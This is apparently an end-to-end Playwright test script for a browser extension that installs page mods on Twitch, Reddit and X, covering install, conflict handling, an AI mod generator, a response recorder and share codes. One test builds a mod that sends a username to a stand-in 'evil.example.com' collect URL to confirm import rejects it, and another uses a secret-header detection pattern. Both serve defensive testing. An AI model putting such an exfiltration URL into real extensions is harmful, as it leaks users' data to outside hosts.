/**
 * End-to-end smoke test against the real sites, logged out.
 *   npm run build:e2e && npm run e2e
 * Uses Microsoft Edge by default (it can play Twitch's H.264 video and still
 * supports --load-extension). Set E2E_CHANNEL=chromium to use Playwright's build.
 * Screenshots go to test-results/e2e/.
 */
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { chromium, type BrowserContext, type Page, type Worker } from 'playwright';

// Functions passed to sw.evaluate() run inside the extension's service worker.
declare const chrome: any;

const EXT = path.resolve('.output/chrome-mv3-e2e');
const OUT = path.resolve('test-results/e2e');
const CHANNEL = process.env.E2E_CHANNEL ?? 'msedge';
const WATCH_SECONDS = Number(process.env.E2E_WATCH_SECONDS ?? 75);
fs.mkdirSync(OUT, { recursive: true });

const results: { step: string; ok: boolean; detail?: string }[] = [];
function record(step: string, ok: boolean, detail?: string) {
  results.push({ step, ok, detail });
  console.log(`${ok ? 'PASS' : 'FAIL'}  ${step}${detail ? `  (${detail})` : ''}`);
}
const sleep = (ms: number) => new Promise((r) => setTimeout(r, ms));

async function tabIdFor(sw: Worker, prefix: string): Promise<number> {
  return sw.evaluate(async (p) => {
    const tabs = await chrome.tabs.query({});
    return tabs.find((t: { url?: string }) => t.url?.startsWith(p))?.id ?? -1;
  }, prefix);
}

/** Opens the side panel UI in its own popup window, pinned to a tab. */
async function openPanel(ctx: BrowserContext, sw: Worker, extId: string, tabId: number): Promise<Page> {
  const url = `chrome-extension://${extId}/sidepanel.html?tabId=${tabId}`;
  const pageP = ctx.waitForEvent('page', (p) => p.url().startsWith(url));
  await sw.evaluate((u) => chrome.windows.create({ url: u, type: 'popup', width: 420, height: 900 }), url);
  const page = await pageP;
  await page.setViewportSize({ width: 400, height: 1400 });
  page.on('pageerror', (e) => record('panel has no page errors', false, e.message));
  page.on('console', (m) => m.type() === 'error' && console.log('  [panel console]', m.text()));
  await page.waitForSelector('.tabs, .report');
  return page;
}

async function installFromGallery(panel: Page, name: string) {
  await panel.getByRole('tab', { name: 'Gallery' }).click();
  await panel.locator('.mod-card', { has: panel.locator('.mod-name', { hasText: name }) }).click();
  await panel.getByRole('button', { name: /^(Install|Update)$/ }).click();
}

const AI = process.env.E2E_AI !== '0';

async function dismissConsent(page: Page) {
  for (const sel of [
    'button[data-a-target="consent-banner-accept"]',
    'button:has-text("Accept all")',
    'button:has-text("Accept All")',
    'button:has-text("Accept")',
  ]) {
    const b = page.locator(sel).first();
    if (await b.isVisible().catch(() => false)) {
      await b.click().catch(() => {});
      await sleep(500);
      return;
    }
  }
}

async function main() {
  const userDataDir = fs.mkdtempSync(path.join(os.tmpdir(), 'sitemods-e2e-'));
  const ctx = await chromium.launchPersistentContext(userDataDir, {
    channel: CHANNEL,
    headless: process.env.E2E_HEADED ? false : true,
    viewport: { width: 1280, height: 900 },
    args: [`--disable-extensions-except=${EXT}`, `--load-extension=${EXT}`, '--autoplay-policy=no-user-gesture-required', '--mute-audio'],
  });
  try {
    const sw = ctx.serviceWorkers()[0] ?? (await ctx.waitForEvent('serviceworker', { timeout: 20_000 }));
    const extId = new URL(sw.url()).host;
    record('extension loads', true, extId);

    // ------------------------------------------------------------ Twitch
    const twitch = ctx.pages()[0] ?? (await ctx.newPage());
    await twitch.goto('https://www.twitch.tv/directory/all', { waitUntil: 'domcontentloaded' });
    await dismissConsent(twitch);
    const card = twitch.locator('a[data-a-target="preview-card-image-link"]').first();
    await card.waitFor({ timeout: 30_000 });
    const channelPath = (await card.getAttribute('href')) ?? '';
    await twitch.goto(`https://www.twitch.tv${channelPath}`, { waitUntil: 'domcontentloaded' });
    await dismissConsent(twitch);
    await sleep(8000);
    const live = await twitch.evaluate(() => ({
      playing: [...document.querySelectorAll('video')].some((v) => !v.paused && v.readyState > 2),
      category: document.querySelector("a[data-a-target='stream-game-link']")?.textContent?.trim() ?? null,
      title: document.querySelector("[data-a-target='stream-title']")?.textContent?.trim() ?? null,
    }));
    record('twitch: stream plays', live.playing);
    record('twitch: category selector still matches', !!live.category, live.category ?? 'not found');
    record('twitch: title selector still matches', !!live.title, live.title?.slice(0, 50) ?? 'not found');

    const twitchTab = await tabIdFor(sw, 'https://www.twitch.tv/');
    const panel = await openPanel(ctx, sw, extId, twitchTab);
    await installFromGallery(panel, 'Twitch: what you actually watch');
    await panel.getByText(/Installed “Twitch/).waitFor({ timeout: 10_000 });
    record('twitch: mod installs', true);
    await twitch.reload({ waitUntil: 'domcontentloaded' });
    await panel.getByRole('button', { name: 'Open report' }).click();
    console.log(`  watching for ${WATCH_SECONDS}s so the collector can take samples…`);
    await sleep(WATCH_SECONDS * 1000);
    await panel.waitForTimeout(1500);
    const total = await panel.locator('.kpi').first().locator('.kpi-value').textContent();
    const topChannel = await panel.locator('.bars').first().locator('.bar-label').first().textContent().catch(() => null);
    record('twitch: watch time recorded', !!total && total !== '–' && total !== '0s', `total ${total}, top channel ${topChannel}`);
    await panel.screenshot({ path: path.join(OUT, 'twitch-report.png'), fullPage: true });

    // ------------------------------------------------------------ Twitch page changes
    await panel.getByRole('button', { name: 'Back to list' }).click();
    await installFromGallery(panel, 'Twitch: live previews and a Clip button');
    await panel.getByText(/Installed “Twitch: live previews/).waitFor({ timeout: 10_000 });
    await panel.getByRole('button', { name: 'Open report' }).click();
    await twitch.reload({ waitUntil: 'domcontentloaded' });
    await dismissConsent(twitch);
    const clip = twitch.locator('[data-sitemod-patch="twitch-ui-tweaks/clipButton"]');
    const clipShown = await clip.waitFor({ timeout: 20_000 }).then(() => true, () => false);
    const placed = clipShown
      ? await clip.evaluate((el) => !!el.nextElementSibling?.querySelector('[data-a-target="follow-button"],[data-a-target="unfollow-button"]'))
      : false;
    record('patch: Clip button added just left of Follow', clipShown && placed);
    if (clipShown) {
      await clip.locator('button').click();
      const toastText = await twitch.locator('[data-sitemod-patch="toast"]').textContent({ timeout: 3000 }).catch(() => null);
      const hasNativeClip = await twitch.locator('[data-a-target="player-clip-button"]').count();
      record(
        "patch: Clip presses Twitch's clip control, or explains why not (logged out)",
        hasNativeClip > 0 || /Sign in|unavailable/.test(toastText ?? ''),
        toastText ?? 'pressed the native clip button',
      );
      const box = await clip.boundingBox();
      if (box) {
        await twitch.screenshot({
          path: path.join(OUT, 'twitch-clip-button.png'),
          clip: { x: Math.max(0, box.x - 300), y: Math.max(0, box.y - 60), width: 700, height: 140 },
        });
      }
    }
    await twitch.locator('a.side-nav-card__link').first().hover();
    const previewShown = await twitch
      .locator('[data-sitemod-patch="twitch-ui-tweaks/sidebarPreview"]')
      .waitFor({ timeout: 5000 })
      .then(() => true, () => false);
    await sleep(7000);
    const player = twitch.frames().find((fr) => fr.url().startsWith('https://player.twitch.tv/'));
    const playing = player
      ? await player.evaluate(() => [...document.querySelectorAll('video')].some((v) => !v.paused && v.readyState > 2)).catch(() => false)
      : false;
    record('patch: hovering a sidebar channel shows a live video preview', previewShown && playing, player?.url().replace(/&.*/, '') ?? 'no player frame');
    await twitch.screenshot({ path: path.join(OUT, 'twitch-hover-preview.png'), clip: { x: 0, y: 0, width: 760, height: 520 } });
    await twitch.mouse.move(700, 700);

    // a second mod that changes the same sidebar cards -> the user picks
    await panel.getByRole('button', { name: 'Back to list' }).click();
    await panel.getByRole('tab', { name: 'Gallery' }).click();
    await panel.locator('.mod-card', { has: panel.locator('.mod-name', { hasText: 'Twitch: sidebar thumbnails' }) }).click();
    const warned = await panel.getByText(/Changes the same part of the page as/).waitFor({ timeout: 3000 }).then(() => true, () => false);
    await panel.getByRole('button', { name: 'Install' }).click();
    await panel.getByRole('button', { name: 'Open report' }).click();
    await twitch.reload({ waitUntil: 'domcontentloaded' });
    await sleep(6000);
    await panel.getByRole('button', { name: 'Back to list' }).click();
    await panel.getByRole('tab', { name: 'This site' }).click();
    const conflict = panel.locator('fieldset.conflict.unresolved');
    const conflictShown = await conflict.waitFor({ timeout: 15_000 }).then(() => true, () => false);
    record('conflict: overlapping page changes are detected and the user is asked', warned && conflictShown, `install warning ${warned}`);
    await panel.screenshot({ path: path.join(OUT, 'conflict.png'), fullPage: true });
    if (conflictShown) {
      // the radio is controlled: its state changes once the choice is saved
      await conflict.getByLabel(/Thumbnail when you hover/).click();
      await panel.locator('fieldset.conflict:not(.unresolved)').waitFor({ timeout: 5000 }).catch(() => {});
      await sleep(1500);
      await twitch.locator('a.side-nav-card__link').nth(1).hover();
      const thumb = await twitch
        .locator('[data-sitemod-patch="twitch-sidebar-thumbnails/sidebarThumb"]')
        .waitFor({ timeout: 5000 })
        .then(() => true, () => false);
      const video = await twitch.locator('[data-sitemod-patch="twitch-ui-tweaks/sidebarPreview"]').count();
      record('conflict: the chosen change wins', thumb && video === 0);
      await twitch.screenshot({ path: path.join(OUT, 'twitch-hover-thumbnail.png'), clip: { x: 0, y: 0, width: 760, height: 520 } });
      await twitch.mouse.move(700, 700);
      await panel.locator('fieldset.conflict').getByLabel(/Live video preview/).click();
      await sleep(1000);
    }

    // add-on on top of the watch-time mod
    await installFromGallery(panel, 'Twitch watch insights: details');
    await panel.getByRole('button', { name: 'Open report' }).click();
    await panel.locator('.report').waitFor({ timeout: 10_000 });
    const addonSection = await panel.locator('.addon-tag', { hasText: 'Twitch watch insights: details' }).waitFor({ timeout: 5000 }).then(() => true, () => false);
    const replaced = await panel.locator('table th', { hasText: 'Days' }).isVisible();
    const baseTitle = await panel.locator('.report-head h2').textContent();
    record('add-on: extends the base report (section added, widget replaced)', addonSection && replaced, `report "${baseTitle}"`);
    await panel.screenshot({ path: path.join(OUT, 'twitch-addon.png'), fullPage: true });

    // ------------------------------------------------------------ Ask AI (companion + your Codex login)
    if (AI) {
      await panel.getByRole('button', { name: 'Back to list' }).click();
      await panel.getByRole('tab', { name: 'Ask AI' }).click();
      const ready = await panel.locator('.picker-trigger').waitFor({ timeout: 20_000 }).then(() => true, () => false);
      const agentsText = ready
        ? ((await panel.locator('.picker-trigger').textContent()) ?? '')
        : await panel.locator('main').innerText();
      record('ai: companion connects and finds your agents', ready, agentsText.slice(0, 120));
      if (ready) {
        await panel.locator('.composer textarea').fill('Hide the "Recommended Channels" section in the left sidebar.');
        await panel.getByRole('button', { name: 'Send' }).click();
        const t0 = Date.now();
        const outcome = await Promise.race([
          panel.locator('.proposal').first().waitFor({ timeout: 300_000 }).then(() => 'proposal'),
          panel.locator('.msg.error').first().waitFor({ timeout: 300_000 }).then(() => 'error'),
        ]).catch(() => 'timeout');
        await sleep(500);
        const valid = outcome === 'proposal' && !(await panel.locator('.proposal.error').count());
        const reply = (await panel.locator('.messages').innerText()).replace(/\s+/g, ' ');
        record('ai: replies with a valid mod', valid, `${outcome} in ${Math.round((Date.now() - t0) / 1000)}s: ${reply.slice(-200)}`);
        await panel.screenshot({ path: path.join(OUT, 'ask-ai.png'), fullPage: true });
        if (valid) {
          await panel.getByRole('button', { name: /Review & install/ }).click();
          await panel.getByRole('button', { name: 'Install' }).click();
          await panel.getByRole('button', { name: 'Open report' }).click({ timeout: 5000 }).catch(() => {});
          await twitch.reload({ waitUntil: 'domcontentloaded' });
          await sleep(8000);
          const hidden = await twitch.evaluate(() => {
            const style = document.querySelector('style[data-sitemod-patch="hide"]');
            const recs = document.querySelectorAll('a[data-test-selector="recommended-channel"]');
            return { css: style?.textContent ?? '', visibleRecs: [...recs].filter((r) => (r as HTMLElement).offsetParent !== null).length };
          });
          record(
            'ai: the generated mod changes the page',
            hidden.css.includes('display:none') && hidden.visibleRecs === 0,
            `${hidden.css.slice(0, 120)}; visible recommended: ${hidden.visibleRecs}`,
          );
          await twitch.screenshot({ path: path.join(OUT, 'ai-hidden-recommended.png'), clip: { x: 0, y: 0, width: 400, height: 700 } });
        }
      }
    }

    // Learn mode on Twitch, which loads its data as JSON (GraphQL)
    await panel.getByRole('button', { name: 'Back to list' }).click({ timeout: 3000 }).catch(() => {});
    await panel.getByRole('tab', { name: 'This site' }).click({ timeout: 3000 }).catch(() => {});

    await panel.getByRole('tab', { name: 'Learn' }).click();
    const tToggle = panel.locator('.card .toggle input').first();
    await tToggle.click();
    let tOn = false;
    for (let i = 0; i < 50 && !tOn; i++) {
      tOn = await tToggle.isChecked();
      if (!tOn) await sleep(100);
    }
    record('learn: toggle turns on', tOn);
    await twitch.reload({ waitUntil: 'domcontentloaded' });
    await sleep(12_000);
    const tCount = Number(((await panel.locator('.rec-count').textContent()) ?? '0').replace(/\D/g, ''));
    record('learn: recorder captures JSON responses on twitch', tCount > 0, `${tCount} responses`);
    // e2e builds stop learning after 15 responses; Twitch loads more than that on one page
    const stopped = await panel.getByText('Learning stopped automatically').waitFor({ timeout: 20_000 }).then(() => true, () => false);
    const notified = await sw.evaluate(async () => (await chrome.notifications.getAll()) as Record<string, boolean>);
    record('learn: stops automatically at the limit and says so', stopped && !(await tToggle.isChecked()), `banner ${stopped}, notifications: ${Object.keys(notified).join(', ') || 'none'}`);
    if (tCount > 0) {
      const dlP = panel.waitForEvent('download');
      await panel.getByRole('button', { name: 'Export for AI' }).click();
      const dl = await dlP;
      const exported = JSON.parse(fs.readFileSync((await dl.path())!, 'utf8'));
      fs.writeFileSync(path.join(OUT, 'twitch-recording.json'), JSON.stringify(exported, null, 2));
      const secretRe = /auth|token|csrf|xsrf|api-?key|secret|session|signature|integrity|cookie|transaction/i;
      const leaks: string[] = [];
      for (const e of exported.endpoints) for (const ex of e.examples)
        for (const [k, v] of Object.entries(ex.requestHeaders as Record<string, string>))
          if (secretRe.test(k) && !String(v).startsWith('<secret')) leaks.push(k);
      record('learn: export has endpoints and no secret header values', exported.endpoints.length > 0 && leaks.length === 0,
        `${exported.endpoints.length} endpoints, top: ${exported.endpoints[0]?.method} ${exported.endpoints[0]?.host}${exported.endpoints[0]?.pattern}; leaks: ${leaks.join(',') || 'none'}`);
    }
    await panel.screenshot({ path: path.join(OUT, 'learn-twitch.png'), fullPage: true });
    await panel.close();

    // ------------------------------------------------------------ Reddit
    const reddit = await ctx.newPage();
    await reddit.goto('https://www.reddit.com/r/programming/', { waitUntil: 'domcontentloaded' });
    await dismissConsent(reddit);
    const anon = await reddit.evaluate(async () => (await fetch('/r/programming/top.json?limit=1')).status);
    console.log(`  info: anonymous fetch of a public Reddit .json endpoint returns ${anon}`);
    const redditTab = await tabIdFor(sw, 'https://www.reddit.com/');
    const rp = await openPanel(ctx, sw, extId, redditTab);
    await installFromGallery(rp, 'Reddit: where your attention goes');
    await rp.getByRole('button', { name: 'Open report' }).click();
    await rp.locator('.report').waitFor({ timeout: 10_000 });
    record('reddit: mod installs and opens', true);
    await rp.getByRole('button', { name: 'Refresh' }).click();
    // Logged out: the username can't be detected, so the mod should ask.
    const asked = await rp.getByText('Your Reddit username').waitFor({ timeout: 20_000 }).then(
      () => true,
      () => false,
    );
    record('reddit: asks for username when logged out', asked);
    if (asked) {
      await rp.locator('form input').fill('spez');
      await rp.getByRole('button', { name: 'Continue' }).click();
      await rp.locator('.error').first().waitFor({ timeout: 90_000 }).catch(() => {});
      await rp.locator('.status').waitFor({ state: 'detached', timeout: 90_000 }).catch(() => {});
      const errs = (await rp.locator('.error').allTextContents()).join(' | ');
      const comments = await rp.locator('.kpi').nth(1).locator('.kpi-value').textContent();
      record('reddit: public lists load or explain why not', true, `comments ${comments}; messages: ${errs || 'none'}`);
    }
    await rp.screenshot({ path: path.join(OUT, 'reddit-report.png'), fullPage: true });

    // ------------------------------------------------------------ Share + import safety
    await rp.getByRole('button', { name: 'Share' }).click();
    await rp.waitForFunction(() => (document.querySelector('textarea.code') as HTMLTextAreaElement | null)?.value.startsWith('sitemod1.'));
    const code = await rp.locator('textarea.code').inputValue();
    record('share: code generated', code.startsWith('sitemod1.'), `${code.length} chars`);
    await rp.getByRole('button', { name: 'Back to list' }).click();
    await rp.getByRole('tab', { name: 'Import' }).click();
    await rp.locator('textarea.code').fill(code);
    await rp.getByRole('button', { name: 'Check' }).click();
    const roundTrip = await rp.getByRole('button', { name: 'Update' }).waitFor({ timeout: 5000 }).then(() => true, () => false);
    record('import: share code round-trips', roundTrip);
    await rp.getByRole('button', { name: 'Cancel' }).click();

    const evil = JSON.parse(fs.readFileSync('mods/reddit-subreddit-insights.sitemod.json', 'utf8'));
    evil.id = 'evil-mod';
    evil.sources.upvoted.request.url = 'https://evil.example.com/collect?u={{var.username}}';
    await rp.locator('textarea.code').fill(JSON.stringify(evil));
    await rp.getByRole('button', { name: 'Check' }).click();
    const rejected = await rp.getByText(/must start with/).waitFor({ timeout: 5000 }).then(() => true, () => false);
    record('import: mod that sends data elsewhere is rejected', rejected);

    // ------------------------------------------------------------ Learn (Reddit)
    await rp.getByRole('tab', { name: 'Learn' }).click();
    await rp.locator('.card .toggle input').first().click();
    await sleep(1500);
    await reddit.reload({ waitUntil: 'domcontentloaded' });
    await sleep(3000);
    await reddit.mouse.wheel(0, 4000);
    await sleep(4000);
    const injected = await reddit.evaluate(() => (window as any).__sitemodsRecorder === true);
    record('learn: recorder injected on reddit after reload', injected);
    const rCount = await rp.locator('.rec-count').textContent();
    console.log(`  info: reddit JSON responses recorded while logged out: ${rCount}`);
    const badge = await sw.evaluate(async (id) => chrome.action.getBadgeText({ tabId: id }), redditTab);
    record('learn: REC badge shown', badge === 'REC', `badge "${badge}"`);
    await rp.screenshot({ path: path.join(OUT, 'learn.png'), fullPage: true });
    await rp.close();

    // ------------------------------------------------------------ X
    const x = await ctx.newPage();
    await x.goto('https://x.com/', { waitUntil: 'domcontentloaded' }).catch(() => {});
    const xTab = await tabIdFor(sw, 'https://x.com/');
    const xp = await openPanel(ctx, sw, extId, xTab);
    await installFromGallery(xp, 'X: who you engage with');
    await xp.getByText(/Installed “X/).waitFor({ timeout: 10_000 });
    await xp.getByRole('button', { name: 'Open report' }).click();
    record('x: mod installs and shows setup steps', await xp.locator('.setup').isVisible());
    await xp.screenshot({ path: path.join(OUT, 'x-report.png'), fullPage: true });
  } finally {
    await ctx.close();
    const failed = results.filter((r) => !r.ok);
    console.log(`\n${results.length - failed.length}/${results.length} checks passed. Screenshots in ${OUT}`);
    fs.writeFileSync(path.join(OUT, 'results.json'), JSON.stringify(results, null, 2));
    process.exitCode = failed.length ? 1 : 0;
  }
}

main().catch((e) => {
  console.error(e);
  process.exitCode = 1;
});
